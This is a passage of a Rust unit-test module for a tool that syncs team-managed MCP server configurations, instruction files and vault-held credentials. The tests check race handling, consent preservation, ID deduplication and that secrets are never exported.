            std::env::temp_dir().join(format!("toolport-sbs917-cleanup-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&scratch);
        std::fs::create_dir_all(&scratch).unwrap();
        let _data = crate::registry::DataDirOverride::set(scratch.join("data"));
        let path = scratch.join("rules.md");
        const TEAM: &str = "team_sbs917_cleanup";
        const CONTENT: &str = "Keep the approved workflow.";
        seed_applied_instructions(TEAM, 1, CONTENT, &path);
        let valid = std::fs::read_to_string(&path).unwrap();

        // A start marker without an end marker is deliberately not rewritten or removed.
        // The path must remain recorded or no later sync would know to retry it.
        std::fs::write(
            &path,
            format!(
                "{}\nunterminated",
                crate::instructions::SENTINEL_START_PREFIX
            ),
        )
        .unwrap();
        apply_instructions_to(TEAM, 2, None, &[]).unwrap();
        let (content, version, recorded) = loaded_instructions();
        assert_eq!(content, None);
        assert_eq!(version, 2);
        assert_eq!(recorded, vec![path.to_string_lossy().to_string()]);

        // Once the file is readable and well-formed again, the unchanged-content cleanup path
        // retries the recorded location and can finally forget it.
        std::fs::write(&path, valid).unwrap();
        apply_instructions_to(TEAM, 2, None, &[]).unwrap();
        let (_, _, recorded) = loaded_instructions();
        assert!(
            !path.exists(),
            "the repaired recorded path should be cleaned"
        );
        assert!(
            recorded.is_empty(),
            "a successful retry may forget the path"
        );
        let _ = std::fs::remove_dir_all(&scratch);
    }

    /// SBS-914: losing the compare-and-set must not delete what we wrote. A team switch that
    /// won the race gets the paths on its own record and reconciles them; only a disconnect
    /// (no team left) makes an empty file the right end state.
    #[test]
    fn a_lost_record_race_hands_written_paths_to_the_winner_instead_of_deleting_them() {
        use crate::instructions::{self, ApplyState, Scope, Strategy, Target};

        let _dirs = crate::registry::data_dir_test_lock();
        let _env = crate::clients::env_test_lock();
        let scratch =
            std::env::temp_dir().join(format!("toolport-sbs914-race-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&scratch);
        std::fs::create_dir_all(&scratch).unwrap();
        let _data = crate::registry::DataDirOverride::set(scratch.join("data"));
        let path = scratch.join("AGENTS.md");
        let key = path.to_string_lossy().to_string();
        let target = Target {
            path: path.clone(),
            strategy: Strategy::SentinelBlock,
            scope: Scope::Team,
            char_cap: None,
            blocked_if_present: None,
        };
        // `connect` gives the team instruction content (the realistic winner of a switch);
        // `team_c` below is the content-less case.
        let connect = |team: &str| {
            let content = if team == "team_c" {
                Value::Null
            } else {
                json!(format!("{team}'s rules"))
            };
            let conn: TeamConnection = serde_json::from_value(json!({
                "serverUrl": "https://teams.example.com",
                "teamId": team,
                "role": "member",
                "teamInstructionsContent": content,
            }))
            .unwrap();
            crate::registry::update(|reg| {
                reg.team = Some(conn);
                Ok(())
            })
            .unwrap();
        };

        // The loser (team_a) finished writing; by the time it records, team_b has won.
        assert_eq!(
            instructions::write_target(&target, "team_a", 3, "a's rules"),
            ApplyState::Applied
        );
        connect("team_b");
        record_applied_instructions(
            "team_a",
            Some("a's rules".into()),
            3,
            vec![key.clone()],
            std::slice::from_ref(&key),
        )
        .unwrap();
        assert!(
            instructions::is_present(&path, Scope::Team),
            "the block is left for the winner to reconcile, not deleted"
        );
        let (content, _, recorded) = loaded_instructions();
        assert_eq!(
            content.as_deref(),
            Some("team_b's rules"),
            "the loser's watermark is not written over the winner's"
        );
        assert_eq!(
            recorded,
            vec![key.clone()],
            "the winner's record now owns the path"
        );
        // The winner's next apply sees the path as Stale for its own content and rewrites it.
        assert_eq!(
            instructions::current_state(&target, "team_b", 1, "b's rules"),
            ApplyState::Stale
        );

        // A winner with NO instruction content (mid-connect, or org instructions off) still
        // adopts the path - it may be about to fill content in - and its own next apply with
        // nothing desired cleans every recorded path, so the block does not linger.
        assert_eq!(
            instructions::write_target(&target, "team_a", 3, "a's rules"),
            ApplyState::Applied
        );
        connect("team_c");
        record_applied_instructions(
            "team_a",
            Some("a's rules".into()),
            3,
            vec![key.clone()],
            std::slice::from_ref(&key),
        )
        .unwrap();
        assert!(path.exists(), "adoption never deletes");
        let (_, _, recorded) = loaded_instructions();
        assert_eq!(
            recorded,
            vec![key.clone()],
            "the content-less winner now owns the path"
        );
        apply_instructions_to("team_c", 1, None, std::slice::from_ref(&target)).unwrap();
        assert!(
            !path.exists(),
            "the winner's no-content pass cleans the adopted block"
        );
        let (_, _, recorded) = loaded_instructions();
        assert!(recorded.is_empty());

        // A disconnect that won leaves no team: nothing could want the block, so it goes.
        assert_eq!(
            instructions::write_target(&target, "team_a", 4, "a's rules"),
            ApplyState::Applied
        );
        crate::registry::update(|reg| {
            reg.team = None;
            Ok(())
        })
        .unwrap();
        record_applied_instructions(
            "team_a",
            Some("a's rules".into()),
            4,
            vec![key.clone()],
            std::slice::from_ref(&key),
        )
        .unwrap();
        assert!(
            !path.exists(),
            "with no team left, our block (and the file we created) is removed"
        );

        // The ordinary case: the set holds and everything is recorded as before.
        assert_eq!(
            instructions::write_target(&target, "team_a", 5, "a's rules"),
            ApplyState::Applied
        );
        connect("team_a");
        record_applied_instructions(
            "team_a",
            Some("a's rules".into()),
            5,
            vec![key.clone()],
            std::slice::from_ref(&key),
        )
        .unwrap();
        let (content, version, recorded) = loaded_instructions();
        assert_eq!(content.as_deref(), Some("a's rules"));
        assert_eq!(version, 5);
        assert_eq!(recorded, vec![key]);
        let _ = std::fs::remove_dir_all(&scratch);
    }

    #[test]
    fn merge_reported_takes_the_max_per_counter() {
        // A log rotation can shrink the local rollup mid-day; the already-reported
        // watermark must win so the re-send never erases counts the server has.
        let mut local = BTreeMap::new();
        local.insert(
            "github".to_string(),
            usage_report::Row {
                calls: 3,
                tokens_saved: 900,
            },
        );
        local.insert(
            "stripe".to_string(),
            usage_report::Row {
                calls: 7,
                tokens_saved: 0,
            },
        );
        let mut reported = HashMap::new();
        reported.insert("github".to_string(), [10, 100]); // rotation ate 7 calls; saved grew
        let merged = merge_reported(&local, Some(&reported));
        assert_eq!(merged["github"], [10, 900]); // max per counter, independently
        assert_eq!(merged["stripe"], [7, 0]); // new server passes through
    }

    #[test]
    fn merge_reported_keeps_servers_the_rollup_no_longer_sees() {
        // A server reported earlier today then trimmed from the logs entirely must
        // survive the merge, or the replacement upsert would zero it server-side.
        let mut reported = HashMap::new();
        reported.insert("github".to_string(), [5, 50]);
        let merged = merge_reported(&BTreeMap::new(), Some(&reported));
        assert_eq!(merged["github"], [5, 50]);
    }

    #[test]
    fn v3_reviewed_global_enable_keeps_consent_and_global_off_survives_sync() {
        let mut registry = Registry::default();
        let config = json!({"servers":[{"id":"reviewed","name":"Reviewed","transport":"stdio","command":"fixture-only","args":[],"env":[]}]});
        apply_team_config(&mut registry, "t1", &config);
        let id = registry.servers[0].id.clone();
        assert!(!registry.server_enabled(&id));
        crate::registry_controller::apply_server_enabled(&mut registry, "default", &id, true, true)
            .unwrap();
        assert!(registry.profiles[0].enabled_server_ids.contains(&id));
        apply_team_config(&mut registry, "t1", &config);
        assert!(registry.server_enabled(&id));
        registry.set_global_server_enabled(&id, false).unwrap();
        apply_team_config(&mut registry, "t1", &config);
        assert!(!registry.server_enabled(&id));
        assert!(registry.profiles[0].enabled_server_ids.contains(&id));
    }

    fn base_registry() -> Registry {
        // Exercise retained v1 fields and releasable team overlays.
        let mut r = Registry {
            version: 1,
            safety_level: None,
            ..Default::default()
        };
        r.servers.push(ServerEntry {
            enabled: false,
            inherit_env: false,
            id: "mine".into(),
            name: "Mine".into(),
            transport: "stdio".into(),
            command: Some("x".into()),
            args: vec![],
            env: vec![],
            url: None,
            source: Some("manual".into()),
            disabled_tools: vec![],
            hide_prompts: false,
            prefer_modern: false,
            cwd: None,
            client_credentials: None,
            request_timeout_ms: None,
            initialize_timeout_ms: None,
            launch: None,
            unknown_fields: serde_json::Map::new(),
        });
        let active = r.active_profile_id.clone().unwrap();
        r.profiles
            .iter_mut()
            .find(|p| p.id == active)
            .unwrap()
            .enabled_server_ids
            .push("mine".into());
        r
    }

    #[test]
    fn pair_target_matching_never_reuses_another_team_or_origin() {
        let mut reg = publisher_registry();
        assert!(pair_target_is_current(
            &reg,
            "https://teams.example.test",
            "publisher-test"
        ));
        assert!(!pair_target_is_current(
            &reg,
            "https://other.example.test",
            "publisher-test"
        ));
        assert!(!pair_target_is_current(
            &reg,
            "https://teams.example.test",
            "other"
        ));
        reg.team = None;
        assert!(!pair_target_is_current(
            &reg,
            "https://teams.example.test",
            "publisher-test"
        ));
    }

    fn publisher_registry() -> Registry {
        let mut r = base_registry();
        r.team = Some(serde_json::from_value(json!({"serverUrl":"https://teams.example.test",
            "teamId":"publisher-test", "role":"admin", "lastVersion":1, "reportingDeviceId":"publisher-device"})).unwrap());
        r
    }

    fn sync_publisher(before: &Registry) -> Registry {
        let mut r = before.clone();
        apply_team_config(
            &mut r,
            "publisher-test",
            &json!({"servers":team_server_export(before)}),
        );
        r.team.as_mut().unwrap().last_version = 2;
        r
    }

    #[test]
    fn publisher_handoff_is_profile_local_preserves_original_and_restores_on_leave() {
        crate::secrets::tests::with_isolated_vault(|| {
            let before = publisher_registry();
            let mut r = sync_publisher(&before);
            let profile = r.active_profile_id();
            let mut other = before.profiles[0].clone();
            other.id = "other".into();
            r.profiles.push(other);
            let id = member_id(&r, "mine");
            assert!(!r.is_enabled(&profile, &id));
            finish_publisher_share(&mut r, &before, &["mine".into()], 2).unwrap();
            assert!(r.is_enabled(&profile, &id));
            assert!(!r.is_enabled(&profile, "mine"));
            assert!(r.is_enabled("other", "mine"));
            assert!(!r.is_enabled("other", &id));
            assert_eq!(crate::local_auth::owner_in(&r, &id).unwrap(), "mine");
            assert!(r.servers.iter().any(|s| s.id == "mine"));
            assert!(
                r.remove_server("mine").is_err(),
                "the saved authentication owner cannot be deleted while in use"
            );
            remove_team(&mut r, "publisher-test");
            assert!(r.is_enabled(&profile, "mine"));
            assert!(r.is_enabled("other", "mine"));
        });
    }

    #[test]
    fn publisher_disabled_selection_stays_off_and_remote_does_not_duplicate_original() {
        crate::secrets::tests::with_isolated_vault(|| {
            let mut before = publisher_registry();
            before.servers[0].transport = "http".into();
            before.servers[0].command = None;
            before.servers[0].url = Some("https://example.com/mcp".into());
            let profile = before.active_profile_id();
            let mut r = sync_publisher(&before);
            let id = member_id(&r, "mine");
            assert!(!r.is_enabled(&profile, &id));
            before.set_server_enabled(&profile, "mine", false).unwrap();
            r = sync_publisher(&before);
            finish_publisher_share(&mut r, &before, &["mine".into()], 2).unwrap();
            assert!(!r.is_enabled(&profile, &id));
            assert!(!r.is_enabled(&profile, "mine"));
        });
    }

    #[test]
    fn publisher_changed_scope_or_target_fails_without_partial_handoff() {
        crate::secrets::tests::with_isolated_vault(|| {
            let before = publisher_registry();
            for field in [
                "team", "origin", "device", "role", "profile", "target", "version",
            ] {
                let mut r = sync_publisher(&before);
                let id = member_id(&r, "mine");
                match field {
                    "team" => r.team.as_mut().unwrap().team_id = "other".into(),
                    "origin" => {
                        r.team.as_mut().unwrap().server_url = "https://other.example.test".into()
                    }
                    "device" => r.team.as_mut().unwrap().reporting_device_id = "other".into(),
                    "role" => r.team.as_mut().unwrap().role = "member".into(),
                    "profile" => {
                        let mut other = r.profiles[0].clone();
                        other.id = "other".into();
                        r.profiles.push(other);
                        r.active_profile_id = Some("other".into());
                    }
                    "version" => r.team.as_mut().unwrap().last_version = 3,
                    _ => {
                        r.servers.iter_mut().find(|s| s.id == id).unwrap().command =
                            Some("different".into())
                    }
                }
                let snapshot = serde_json::to_value(&r).unwrap();
                let result = finish_publisher_share(&mut r, &before, &["mine".into()], 2);
                if field == "target" {
                    // A changed Team copy fails only its own selection, and keeps
                    // the working personal route.
                    let handoffs = result.unwrap();
                    assert_eq!(handoffs[0].outcome, HandoffOutcome::Attention);
                    assert!(handoffs[0]
                        .message
                        .ends_with("Your personal server stays on in this profile."));
                } else {
                    assert!(result.is_err(), "{field}");
                }
                assert_eq!(serde_json::to_value(&r).unwrap(), snapshot);
            }
        });
    }

    #[test]
    fn publisher_local_auth_rejects_changed_destination_and_detaches_only_on_review() {
        crate::secrets::tests::with_isolated_vault(|| {
            let before = publisher_registry();
            let mut r = sync_publisher(&before);
            let id = member_id(&r, "mine");
            finish_publisher_share(&mut r, &before, &["mine".into()], 2).unwrap();
            r.servers.iter_mut().find(|s| s.id == id).unwrap().command = Some("different".into());
            assert!(crate::local_auth::owner_in(&r, &id).is_err());
            crate::local_auth::detach_changed(&mut r, &id).unwrap();
            assert_eq!(crate::local_auth::owner_in(&r, &id).unwrap(), id);
            assert_eq!(
                r.servers
                    .iter()
                    .find(|s| s.id == "mine")
                    .unwrap()
                    .command
                    .as_deref(),
                Some("x")
            );
        });
    }

    #[test]
    fn publisher_scope_restriction_survives_sync_and_values_never_export() {
        crate::secrets::tests::with_isolated_vault(|| {
            let mut before = publisher_registry();
            before.servers[0].env = vec![serde_json::from_value(
                json!({"key":"LOCAL_INPUT","value":"LOCAL_SENTINEL","secret":false}),
            )
            .unwrap()];
            before.profiles[0]
                .tool_scope
                .insert("mine".into(), vec!["read".into()]);
            let mut r = sync_publisher(&before);
            let id = member_id(&r, "mine");
            finish_publisher_share(&mut r, &before, &["mine".into()], 2).unwrap();
            let cfg = json!({"servers":team_server_export(&before)});
            assert!(!cfg.to_string().contains("LOCAL_SENTINEL"));
            apply_team_config(&mut r, "publisher-test", &cfg);
            assert_eq!(
                r.profiles[0].tool_scope.get(&id),
                Some(&vec!["read".into()])
            );
            assert_eq!(
                r.servers.iter().find(|s| s.id == id).unwrap().env[0]
                    .value
                    .as_deref(),
                Some("LOCAL_SENTINEL")
            );
        });
    }

    #[test]
    fn publisher_auth_uses_one_vault_owner_and_refuses_existing_managed_credentials() {
        crate::secrets::tests::with_isolated_vault(|| {
            let before = publisher_registry();
            let mut r = sync_publisher(&before);
            let id = member_id(&r, "mine");
            crate::registry::save(&r).unwrap();
            crate::secrets::set_secret(&id, crate::secrets::HTTP_AUTH_KEY, "independent-synthetic")
                .unwrap();
            let refused = finish_publisher_share(&mut r, &before, &["mine".into()], 2).unwrap();
            assert_eq!(refused[0].outcome, HandoffOutcome::Attention);
            assert!(r.is_enabled(&r.active_profile_id(), "mine"));
            assert!(!r.is_enabled(&r.active_profile_id(), &id));
            crate::secrets::delete_secret(&id, crate::secrets::HTTP_AUTH_KEY).unwrap();
            crate::secrets::set_secret("mine", crate::secrets::HTTP_AUTH_KEY, "personal-synthetic")
                .unwrap();
            finish_publisher_share(&mut r, &before, &["mine".into()], 2).unwrap();
            crate::registry::save(&r).unwrap();
            assert_eq!(
                crate::secrets::get_secret(&id, crate::secrets::HTTP_AUTH_KEY).as_deref(),
                Some("personal-synthetic")
            );
            crate::secrets::set_secret(&id, "__oauth_state__", "rotated-synthetic").unwrap();
            assert_eq!(
                crate::secrets::get_secret("mine", "__oauth_state__").as_deref(),
                Some("rotated-synthetic")
            );
            assert_eq!(
                crate::local_auth::owner(&id).unwrap(),
                crate::local_auth::owner("mine").unwrap()
            );
            r.servers.iter_mut().find(|s| s.id == id).unwrap().command = Some("untrusted".into());
            crate::registry::save(&r).unwrap();
            assert!(crate::secrets::get_secret_result(&id, crate::secrets::HTTP_AUTH_KEY).is_err());
            crate::local_auth::detach_changed(&mut r, &id).unwrap();
            crate::registry::save(&r).unwrap();
            assert!(crate::secrets::get_secret(&id, crate::secrets::HTTP_AUTH_KEY).is_none());
            assert_eq!(
                crate::secrets::get_secret("mine", crate::secrets::HTTP_AUTH_KEY).as_deref(),
                Some("personal-synthetic")
            );
        });
    }

    fn active_enabled(r: &Registry) -> Vec<String> {
        let active = r.active_profile_id.clone().unwrap();
        r.profiles
            .iter()
            .find(|p| p.id == active)
            .unwrap()
            .enabled_server_ids
            .clone()
    }

    fn member_id(registry: &Registry, original: &str) -> String {
        registry
            .servers
            .iter()
            .find(|s| saved_team_original_id(s) == Some(original))
            .unwrap_or_else(|| panic!("missing team entry {original}"))
            .id
            .clone()
    }

    #[test]
    fn activation_pilot_binding_survives_main_identity_migration() {
        let mut r = base_registry();
        r.team = Some(
            serde_json::from_value(json!({
                "serverUrl":"http://localhost:8787", "teamId":"t1", "role":"admin",
                "lastVersion":2, "managedServerIds":{"team_audit-echo":"Audit Echo"}
            }))
            .unwrap(),
        );
        r.servers.push(
            serde_json::from_value(json!({
                "id":"team_audit-echo", "name":"Echo", "transport":"stdio",
                "command":"python3", "source":"team:t1"
            }))
            .unwrap(),
        );
        consent_to(&mut r, "team_audit-echo");
        let config = json!({"servers":[{"id":"Audit Echo", "name":"Echo", "transport":"stdio", "command":"python3"}]});
        apply_team_config(&mut r, "t1", &config);
        assert_eq!(member_id(&r, "Audit Echo"), "team_audit-echo");
        assert!(active_enabled(&r).contains(&"team_audit-echo".to_string()));
        assert_eq!(
            r.team.as_ref().unwrap().managed_server_ids["team_audit-echo"],
            "Audit Echo"
        );
        // A new execution definition still loses standing consent.
        let changed = json!({"servers":[{"id":"Audit Echo", "name":"Echo", "transport":"stdio", "command":"node"}]});
        apply_team_config(&mut r, "t1", &changed);
        assert!(!active_enabled(&r).contains(&"team_audit-echo".to_string()));
    }

    #[test]
    fn legacy_1212_binding_gains_reporting_identity_without_renaming() {
        let mut r = base_registry();
        r.team = Some(
            serde_json::from_value(json!({
                "serverUrl":"http://localhost:8787", "teamId":"t1", "role":"member", "lastVersion":1
            }))
            .unwrap(),
        );
        r.servers.push(
            serde_json::from_value(json!({
                "id":"team_audit-echo", "name":"Echo", "transport":"stdio",
                "command":"python3", "args":["echo.py"], "source":"team:t1"
            }))
            .unwrap(),
        );
        consent_to(&mut r, "team_audit-echo");
        let config = json!({"servers":[{"id":"audit-echo", "name":"Echo", "transport":"stdio", "command":"python3", "args":["echo.py"]}]});
        apply_team_config(&mut r, "t1", &config);
        assert_eq!(member_id(&r, "audit-echo"), "team_audit-echo");
        assert_eq!(
            r.team.as_ref().unwrap().managed_server_ids["team_audit-echo"],
            "audit-echo"
        );
        assert!(active_enabled(&r).contains(&"team_audit-echo".to_string()));
        let before = serde_json::to_value(&r).unwrap();
        apply_team_config(&mut r, "t1", &config);
        assert_eq!(serde_json::to_value(&r).unwrap(), before);
    }

    #[test]
    fn managed_identity_preserves_raw_ids_and_local_bindings_when_reordered() {
        let mut r = base_registry();
        r.team = Some(
            serde_json::from_value(json!({
                "serverUrl": "http://localhost:8787", "teamId": "t1", "role": "admin",
                "memberName": "A", "lastVersion": 1
            }))
            .unwrap(),
        );
        let servers = vec![
            json!({"id":"Audit Echo", "transport":"stdio", "command":"python3"}),
            json!({"id":"audit-echo", "transport":"stdio", "command":"node"}),
            json!({"id":"audit_echo", "transport":"stdio", "command":"ruby"}),
        ];
        apply_team_config(&mut r, "t1", &json!({"servers":servers}));
        let before = r.team.as_ref().unwrap().managed_server_ids.clone();
        assert_eq!(before.len(), 3);
        let commands: HashMap<_, _> = r
            .servers
            .iter()
            .map(|s| (s.id.clone(), s.command.clone()))
            .collect();
        let reversed: Vec<_> = servers.into_iter().rev().collect();
        apply_team_config(&mut r, "t1", &json!({"servers":reversed}));
        assert_eq!(r.team.as_ref().unwrap().managed_server_ids, before);
        for server in &r.servers {
            assert_eq!(commands[&server.id], server.command);
        }
        let records = vec![
            json!({"serverId":"team_audit-echo", "teamId":"t1", "ok":true}),
            json!({"serverId":"team_audit-echo", "teamId":"other", "ok":true}),
            json!({"server":"team_audit_echo", "ok":true}),
        ];
        assert_eq!(
            canonical_team_audit(&records, &["team_audit-echo".into()], "t1").len(),
            1
        );
    }

    #[test]
    fn merge_adds_team_servers_without_touching_local() {
        let mut r = base_registry();
        let cfg = json!({ "servers": [
            { "id": "github", "name": "GitHub", "transport": "http", "url": "https://1.2.3.4/mcp",
              "env": [{ "key": "TOKEN", "secret": true }], "requestTimeoutMs": 90_000 },
            { "id": "stripe", "name": "Stripe", "transport": "http", "url": "https://1.2.3.5/mcp" }
        ]});
        assert_eq!(apply_team_config(&mut r, "t1", &cfg).applied, 2);

        assert!(
            r.servers.iter().any(|s| s.id == "mine"),
            "local server preserved"
        );
        let github = member_id(&r, "github");
        let stripe = member_id(&r, "stripe");
        let gh = r.servers.iter().find(|s| s.id == github).unwrap();
        assert_eq!(gh.source.as_deref(), Some("team:t1"));
        assert_eq!(gh.env[0].key, "TOKEN");
        assert_eq!(gh.request_timeout_ms, Some(90_000));
        assert!(
            gh.env[0].value.is_none(),
            "no secret value carried from the team"
        );

        let enabled = active_enabled(&r);
        assert!(enabled.contains(&github));
        assert!(enabled.contains(&stripe));
        assert!(
            enabled.contains(&"mine".to_string()),
            "local enablement preserved"
        );
    }

    #[test]
    fn re_sync_replaces_team_servers() {
        let mut r = base_registry();
        apply_team_config(
            &mut r,
            "t1",
            &json!({ "servers": [
                { "id": "a", "name": "A", "transport": "http", "url": "https://1.2.3.4/mcp" },
                { "id": "b", "name": "B", "transport": "http", "url": "https://1.2.3.5/mcp" }
            ]}),
        );
        let a = member_id(&r, "a");
        let b = member_id(&r, "b");
        // Team drops "b", adds "c".
        apply_team_config(
            &mut r,
            "t1",
            &json!({ "servers": [
                { "id": "a", "name": "A", "transport": "http", "url": "https://1.2.3.4/mcp" },
                { "id": "c", "name": "C", "transport": "http", "url": "https://1.2.3.6/mcp" }
            ]}),
        );
        let team_ids: Vec<_> = r
            .servers
            .iter()
            .filter(|s| s.source.as_deref() == Some("team:t1"))
            .map(|s| s.id.clone())
            .collect();
        assert_eq!(team_ids.len(), 2);
        assert!(team_ids.contains(&a));
        assert!(team_ids.contains(&member_id(&r, "c")));
        assert!(!team_ids.contains(&b), "removed team server is gone");
        assert!(!active_enabled(&r).contains(&b), "no stale profile entry");
    }

    #[test]
    fn re_sync_preserves_enablement_in_a_non_active_profile() {
        // A team server the member enabled in a NON-active profile must survive re-sync.
        // The old code captured prior enablement from the active profile only, stripped the
        // team ids from every profile, and re-enabled just the active one — so a non-active
        // enablement was lost on every sync (SOU-20).
        let mut r = base_registry();
        r.profiles.push(crate::registry::Profile {
            id: "p2".into(),
            name: "Second".into(),
            enabled_server_ids: Vec::new(),
            tool_scope: Default::default(),
            instructions: None,
            unknown_fields: Default::default(),
        });
        let cfg = json!({ "servers": [
            { "id": "review1", "name": "Review1", "transport": "stdio", "command": "run-me" }
        ]});
        // First sync adds the review server (present, but left OFF everywhere until opt-in).
        apply_team_config(&mut r, "t1", &cfg);
        let id = member_id(&r, "review1");
        assert!(r.servers.iter().any(|s| s.id == id));
        // Member consents to it in the NON-active profile p2.
        r.profiles
            .iter_mut()
            .find(|p| p.id == "p2")
            .unwrap()
            .enabled_server_ids
            .push(id.clone());

        // Re-sync with the same config: the non-active-profile consent must be restored.
        apply_team_config(&mut r, "t1", &cfg);
        let p2 = r.profiles.iter().find(|p| p.id == "p2").unwrap();
        assert!(
            p2.enabled_server_ids.contains(&id),
            "team server enabled in a non-active profile survives re-sync"
        );
        // A review server with no consent in the active profile is still not auto-enabled there.
        assert!(!active_enabled(&r).contains(&id));
    }

    #[test]
    fn colliding_team_ids_are_deduped_not_overwritten() {
        // Two team entries whose ids slugify to the same value must both survive with
        // DISTINCT ids. The old code built ids without dedup, so both became "team_my-server"
        // and collided on secrets/profiles/tool-prefixes, silently dropping one (SOU-20).
        let mut r = base_registry();
        let cfg = json!({ "servers": [
            { "id": "My Server", "name": "First", "transport": "http", "url": "https://1.2.3.4/mcp" },
            { "id": "my-server", "name": "Second", "transport": "http", "url": "https://1.2.3.5/mcp" }
        ]});
        let outcome = apply_team_config(&mut r, "t1", &cfg);
        assert_eq!(outcome.applied, 2, "both team servers applied");
        let team_ids: Vec<String> = r
            .servers
            .iter()
            .filter(|s| s.source.as_deref() == Some("team:t1"))
            .map(|s| s.id.clone())
            .collect();
        assert_eq!(
            team_ids.len(),
            2,
            "two team server entries, not one overwriting the other"
        );
        let unique: std::collections::HashSet<&String> = team_ids.iter().collect();
        assert_eq!(
            unique.len(),
            2,
            "the colliding ids were deduped to distinct ids"
        );
    }

    #[test]
    fn leaving_a_team_does_not_give_its_vault_namespace_to_the_next_team() {
        let mut registry = base_registry();
        let config = json!({"servers":[{"id":"shared", "name":"Shared", "transport":"http", "url":"https://first.example/mcp"}]});
        apply_team_config(&mut registry, "first", &config);
        let old_id = registry
            .servers
            .iter()
            .find(|s| is_team_server(s, "team:first"))
            .unwrap()
            .id
            .clone();
        remove_team(&mut registry, "first");
        // remove_team deliberately leaves the vault intact. A different team
        // must never acquire that token by reusing the same original entry id.
        let config = json!({"servers":[{"id":"shared", "name":"Shared", "transport":"http", "url":"https://second.example/mcp"}]});
        apply_team_config(&mut registry, "second", &config);
        let new_id = &registry
            .servers
            .iter()
            .find(|s| is_team_server(s, "team:second"))
            .unwrap()
            .id;
        assert_ne!(new_id, &old_id);
    }

    #[test]
    fn legacy_prefix_match_cannot_transfer_another_entries_vault_id_or_consent() {
        for old_id in ["team_db-prod", "team_db-2"] {
            let mut registry = base_registry();
            let mut old: ServerEntry = serde_json::from_value(json!({
                "id": old_id, "name": "Database", "transport": "stdio",
                "command": "db-server", "source": "team:t1"
            }))
            .unwrap();
            old.unknown_fields.remove(TEAM_ORIGINAL_ID_FIELD);
            registry.servers.push(old);
            registry.profiles[0].enabled_server_ids.push(old_id.into());
            let outcome = apply_team_config(
                &mut registry,
                "t1",
                &json!({ "servers": [{
                    "id": "db", "name": "Database", "transport": "stdio", "command": "db-server"
                }]}),
            );
            let added = registry
                .servers
                .iter()
                .find(|s| is_team_server(s, "team:t1"))
                .unwrap();
            assert_ne!(
                added.id, old_id,
                "an ambiguous legacy suffix must not transfer vault ownership"
            );
            assert_eq!(outcome.review, 1);
            assert!(!active_enabled(&registry).contains(&added.id));
        }
    }

    #[test]
    fn team_export_preserves_bound_secret_flag_markers() {
        let mut registry = Registry::default();
        registry.servers.push(
            serde_json::from_value(json!({
                "id":"bound", "name":"Bound", "transport":"stdio", "command":"server",
                "args":["--token", "<launch-input>", "--password", "literal-secret"],
                "launch": { "inputs":[{"key":"TOKEN", "label":"Token", "secret":true}],
                    "bindings":[{"index":1,"parts":[{"kind":"input","key":"TOKEN"}]}] }
            }))
            .unwrap(),
        );
        let exported = team_server_export(&registry);
        assert_eq!(exported[0]["args"][1], "<launch-input>");
        assert!(!exported.to_string().contains("literal-secret"));
        assert!(matches!(
            classify_team_server(&exported[0], "team:t1"),
            TeamClass::Review(_)
        ));
    }

    #[test]
    fn reordered_slug_collisions_keep_their_local_setup_ids_and_consent() {
        let mut registry = base_registry();
        let mut config = json!({ "servers": [
            { "id": "a b", "name": "First", "transport": "stdio", "command": "node",
              "args": ["server.js", "<launch-input>"],
              "launch": { "inputs": [{ "key": "DIR", "label": "Directory", "secret": false }],
                          "bindings": [{ "index": 1, "parts": [{ "kind": "input", "key": "DIR" }] }] } },
            { "id": "a-b", "name": "Second", "transport": "stdio", "command": "node",
              "args": ["server.js", "<launch-input>"],
              "launch": { "inputs": [{ "key": "DIR", "label": "Directory", "secret": false }],
                          "bindings": [{ "index": 1, "parts": [{ "kind": "input", "key": "DIR" }] }] } }
        ]});
        assert_eq!(apply_team_config(&mut registry, "t1", &config).review, 2);
        let mut ids = HashMap::new();
        for server in &mut registry.servers {
            if let Some(original) = saved_team_original_id(server).map(str::to_string) {
                server.launch.as_mut().unwrap().inputs[0].value =
                    Some(format!("/member/{original}"));
                ids.insert(original, server.id.clone());
            }
        }
        registry.profiles[0]
            .enabled_server_ids
            .push(ids["a b"].clone());

        registry = serde_json::from_str(&serde_json::to_string(&registry).unwrap()).unwrap();

        config["servers"].as_array_mut().unwrap().reverse();
        let outcome = apply_team_config(&mut registry, "t1", &config);
        assert_eq!(outcome.review, 1);
        for server in &registry.servers {
            if let Some(original) = saved_team_original_id(server) {
                assert_eq!(server.id, ids[original]);
                assert_eq!(
                    server.launch.as_ref().unwrap().inputs[0].value.as_deref(),
                    Some(format!("/member/{original}").as_str())
                );
            }
        }
        let enabled = active_enabled(&registry);
        assert!(enabled.contains(&ids["a b"]));
        assert!(!enabled.contains(&ids["a-b"]));
    }

    #[test]
    fn ambiguous_legacy_slug_collisions_do_not_reuse_vault_ids() {
        let mut registry = base_registry();
        let mut config = json!({ "servers": [
            { "id": "a b", "name": "Same", "transport": "stdio", "command": "run-me" },
            { "id": "a-b", "name": "Same", "transport": "stdio", "command": "run-me" }
        ]});
        apply_team_config(&mut registry, "t1", &config);
        let mut count = 0;
        for server in &mut registry.servers {
            if saved_team_original_id(server).is_some() {
                server.unknown_fields.remove(TEAM_ORIGINAL_ID_FIELD);
                server.id = if count == 0 {
                    "team_a-b".into()
                } else {
                    "team_a-b-2".into()
                };
                count += 1;
            }
        }
        registry.profiles[0]
            .enabled_server_ids
            .push("team_a-b".into());
        config["servers"].as_array_mut().unwrap().reverse();
        let outcome = apply_team_config(&mut registry, "t1", &config);
        assert_eq!(outcome.review, 2);
        assert!(registry
            .servers
            .iter()
            .filter(|server| saved_team_original_id(server).is_some())
            .all(|server| server.id != "team_a-b" && server.id != "team_a-b-2"));
    }

    #[test]
    fn team_id_does_not_collide_with_an_existing_local_server() {
        // A team server whose id would slugify onto an EXISTING local server's id must be
        // deduped against the whole registry, not just this sync's batch — otherwise team
        // sync would overwrite the member's own server's secrets/profile/tool routing.
        let mut r = base_registry();
        r.servers.push(ServerEntry {
            enabled: false,
            inherit_env: false,
            id: "team_github".into(),
            name: "My own".into(),
            transport: "stdio".into(),
            command: Some("x".into()),
            args: vec![],
            env: vec![],
            url: None,
            source: Some("manual".into()),
            disabled_tools: vec![],
            hide_prompts: false,
            prefer_modern: false,
            cwd: None,
            client_credentials: None,
            request_timeout_ms: None,
            initialize_timeout_ms: None,
            launch: None,
            unknown_fields: serde_json::Map::new(),
        });
        let cfg = json!({ "servers": [
            { "id": "github", "name": "GitHub", "transport": "http", "url": "https://1.2.3.4/mcp" }
        ]});
